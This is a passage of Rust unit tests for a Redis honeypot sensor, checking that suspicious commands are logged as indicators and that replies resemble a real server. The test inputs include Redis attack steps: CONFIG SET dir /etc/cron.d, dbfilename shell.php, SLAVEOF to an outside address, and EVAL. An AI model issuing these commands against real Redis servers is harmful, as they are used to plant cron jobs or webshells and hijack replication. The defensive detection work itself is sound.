        session.dispatch(&set(&[0xFE], b"two"));
        assert_eq!(session.dispatch(&get(&[0xFF])).0, resp::bulk_string("one"));
        assert_eq!(session.dispatch(&get(&[0xFE])).0, resp::bulk_string("two"));
    }

    #[test]
    fn get_wrong_arity_is_error() {
        let mut session = new_session();
        let (response, _events) = session.dispatch(&args(&["GET"]));
        assert!(response.starts_with(b"-"));
    }

    // ---------------------------------------------------------------------------------------
    // Session::dispatch - CONFIG SET dir/dbfilename (filesystem-write indicator)
    // ---------------------------------------------------------------------------------------

    #[test]
    fn config_set_dir_is_logged_as_indicator() {
        let mut session = new_session();
        let (response, events) = session.dispatch(&args(&["CONFIG", "SET", "dir", "/etc/cron.d"]));
        assert_eq!(response, resp::simple_string("OK"));
        assert_eq!(events.len(), 1);
        let event = &events[0];
        assert_eq!(event.signal_type, SIGNAL_HONEYPOT_COMMAND_EXEC);
        assert_eq!(
            event.metadata.get("command").and_then(|v| v.as_str()),
            Some("CONFIG SET")
        );
        assert_eq!(
            event.metadata.get("param").and_then(|v| v.as_str()),
            Some("dir")
        );
        assert_eq!(
            event.metadata.get("value").and_then(|v| v.as_str()),
            Some("/etc/cron.d")
        );
    }

    #[test]
    fn config_set_dbfilename_is_logged_as_indicator() {
        let mut session = new_session();
        let (_response, events) =
            session.dispatch(&args(&["CONFIG", "SET", "dbfilename", "shell.php"]));
        assert_eq!(events.len(), 1);
        assert_eq!(
            events[0].metadata.get("param").and_then(|v| v.as_str()),
            Some("dbfilename")
        );
    }

    #[test]
    fn config_set_dir_param_match_is_case_insensitive() {
        let mut session = new_session();
        let (_response, events) = session.dispatch(&args(&["CONFIG", "SET", "DIR", "/tmp/x"]));
        assert_eq!(
            events.len(),
            1,
            "CONFIG SET DIR (uppercase) must still be logged"
        );
    }

    #[test]
    fn config_set_other_param_replies_ok_without_event() {
        // Only dir/dbfilename are named as filesystem-write indicators by the design spec; a
        // benign CONFIG SET must still succeed (this sensor never really persists config either
        // way) but must not manufacture an indicator event for it.
        let mut session = new_session();
        let (response, events) = session.dispatch(&args(&["CONFIG", "SET", "maxmemory", "100mb"]));
        assert_eq!(response, resp::simple_string("OK"));
        assert!(events.is_empty());
    }

    #[test]
    fn config_unknown_subcommand_is_error() {
        let mut session = new_session();
        let (response, events) = session.dispatch(&args(&["CONFIG", "RESETSTAT"]));
        assert!(response.starts_with(b"-"));
        assert!(events.is_empty());
    }

    // ---------------------------------------------------------------------------------------
    // Session::dispatch - SLAVEOF / REPLICAOF
    // ---------------------------------------------------------------------------------------

    #[test]
    fn slaveof_is_logged_as_indicator() {
        let mut session = new_session();
        let (response, events) = session.dispatch(&args(&["SLAVEOF", "198.51.100.50", "6379"]));
        assert_eq!(response, resp::simple_string("OK"));
        assert_eq!(events.len(), 1);
        let event = &events[0];
        assert_eq!(event.signal_type, SIGNAL_HONEYPOT_COMMAND_EXEC);
        assert_eq!(
            event.metadata.get("command").and_then(|v| v.as_str()),
            Some("SLAVEOF")
        );
        let recorded_args: Vec<&str> = event.metadata["args"]
            .as_array()
            .unwrap()
            .iter()
            .map(|v| v.as_str().unwrap())
            .collect();
        assert_eq!(recorded_args, vec!["198.51.100.50", "6379"]);
    }

    #[test]
    fn replicaof_no_one_is_logged_with_command_name_preserved() {
        let mut session = new_session();
        let (response, events) = session.dispatch(&args(&["REPLICAOF", "NO", "ONE"]));
        assert_eq!(response, resp::simple_string("OK"));
        assert_eq!(
            events[0].metadata.get("command").and_then(|v| v.as_str()),
            Some("REPLICAOF")
        );
    }

    // ---------------------------------------------------------------------------------------
    // Session::dispatch - EVAL / SCRIPT
    // ---------------------------------------------------------------------------------------

    #[test]
    fn eval_replies_error_and_emits_command_exec() {
        let mut session = new_session();
        let (response, events) = session.dispatch(&args(&[
            "EVAL",
            "return redis.call('set', KEYS[1], ARGV[1])",
            "1",
            "k",
            "v",
        ]));
        assert!(response.starts_with(b"-"), "EVAL must reply an error");
        assert_eq!(events.len(), 1);
        assert_eq!(
            events[0].metadata.get("command").and_then(|v| v.as_str()),
            Some("EVAL")
        );
    }

    #[test]
    fn script_replies_error_and_emits_command_exec() {
        let mut session = new_session();
        let (response, events) = session.dispatch(&args(&["SCRIPT", "LOAD", "return 1"]));
        assert!(response.starts_with(b"-"));
        assert_eq!(events.len(), 1);
        assert_eq!(
            events[0].metadata.get("command").and_then(|v| v.as_str()),
            Some("SCRIPT")
        );
    }

    // ---------------------------------------------------------------------------------------
    // Session::dispatch - unknown commands
    // ---------------------------------------------------------------------------------------

    #[test]
    fn unknown_command_replies_error_with_no_events() {
        let mut session = new_session();
        let (response, events) = session.dispatch(&args(&["FOOBARBAZ"]));
        assert!(response.starts_with(b"-ERR"));
        let text = String::from_utf8_lossy(&response);
        assert!(text.to_uppercase().contains("UNKNOWN COMMAND"));
        assert!(events.is_empty());
    }

    // ---------------------------------------------------------------------------------------
    // protocol_label on every event kind this module can emit
    // ---------------------------------------------------------------------------------------

    #[test]
    fn every_emitted_event_carries_redis_protocol_label_and_sensor() {
        let mut session = new_session();
        let mut all_events = vec![connection_event(
            ip("203.0.113.7"),
            None,
            Uuid::now_v7(),
            false,
        )];
        all_events.extend(session.dispatch(&args(&["AUTH", "pw"])).1);
        all_events.extend(session.dispatch(&args(&["SET", "k", "v"])).1);
        all_events.extend(session.dispatch(&args(&["CONFIG", "SET", "dir", "/tmp"])).1);
        all_events.extend(
            session
                .dispatch(&args(&["SLAVEOF", "198.51.100.50", "6379"]))
                .1,
        );
        all_events.extend(session.dispatch(&args(&["EVAL", "return 1", "0"])).1);

        assert!(!all_events.is_empty());
        for event in &all_events {
            assert_eq!(event.sensor, "redis");
            assert_eq!(event.protocol, PROTO_TCP);
            assert_eq!(
                event
                    .metadata
                    .get("protocol_label")
                    .and_then(|v| v.as_str()),
                Some("redis")
            );
        }
    }

    /// Drive one command of every event-emitting kind through `session` and collect the events.
    fn every_kind_of_event(mut session: Session) -> Vec<SensorEvent> {
        let mut events = Vec::new();
        for cmd in [
            args(&["AUTH", "pw"]),
            args(&["SET", "k", "v"]),
            args(&["CONFIG", "SET", "dir", "/tmp"]),
            args(&["SLAVEOF", "198.51.100.50", "6379"]),
            args(&["EVAL", "return 1", "0"]),
        ] {
            events.extend(session.dispatch(&cmd).1);
        }
        events
    }

    #[test]
    fn connection_event_marks_tls_only_when_tls() {
        let plain = connection_event(ip("203.0.113.7"), None, Uuid::now_v7(), false);
        assert!(plain.metadata.get("tls").is_none());
        let tls = connection_event(ip("203.0.113.7"), None, Uuid::now_v7(), true);
        assert_eq!(
            tls.metadata.get("tls").and_then(|v| v.as_bool()),
            Some(true)
        );
        assert_eq!(
            tls.metadata.get("protocol_label").and_then(|v| v.as_str()),
            Some("redis")
        );
    }

    #[test]
    fn tls_session_tags_every_event_it_emits() {
        let session = new_session().with_tls(true);
        let events = every_kind_of_event(session);
        assert_eq!(events.len(), 5, "AUTH, SET, CONFIG SET, SLAVEOF, EVAL");
        for event in &events {
            assert_eq!(
                event.metadata.get("tls").and_then(|v| v.as_bool()),
                Some(true),
                "{:?}",
                event.metadata
            );
        }
    }

    #[test]
    fn plain_session_events_have_no_tls_key() {
        let session = new_session();
        let events = every_kind_of_event(session);
        assert_eq!(events.len(), 5);
        for event in &events {
            assert!(event.metadata.get("tls").is_none(), "{:?}", event.metadata);
        }
    }

    #[test]
    fn ping_echoes_its_argument() {
        let mut s = new_session();
        assert_eq!(
            s.dispatch(&args(&["PING"])).0,
            crate::resp::simple_string("PONG")
        );
        assert_eq!(
            s.dispatch(&args(&["PING", "hello"])).0,
            crate::resp::bulk_string("hello")
        );
    }

    #[test]
    fn unknown_command_error_keeps_case_and_lists_args() {
        // The old reply uppercased the command and dropped the args clause - both one-probe tells.
        let msg = unknown_command_error(&[b"FooBar", b"alpha", b"beta"]);
        assert!(msg.contains("unknown command 'FooBar'"), "{msg}");
        assert!(
            msg.contains("with args beginning with: 'alpha', 'beta', "),
            "{msg}"
        );
    }

    #[test]
    fn info_is_live_not_a_frozen_stub() {
        let mut s = new_session();
        let (reply, _) = s.dispatch(&args(&["INFO"]));
        let text = String::from_utf8_lossy(&reply);
        // A per-process run_id/master_replid and the real pid replace the old frozen stub, which
        // had no run_id and baked in process_id:1 / uptime_in_seconds:3600.
        assert!(text.contains("run_id:"), "INFO missing run_id");
        assert!(
            text.contains("master_replid:"),
            "INFO missing master_replid"
        );
        assert!(
            text.contains(&format!("process_id:{}", std::process::id())),
            "INFO process_id is not the real pid"
        );
    }
}
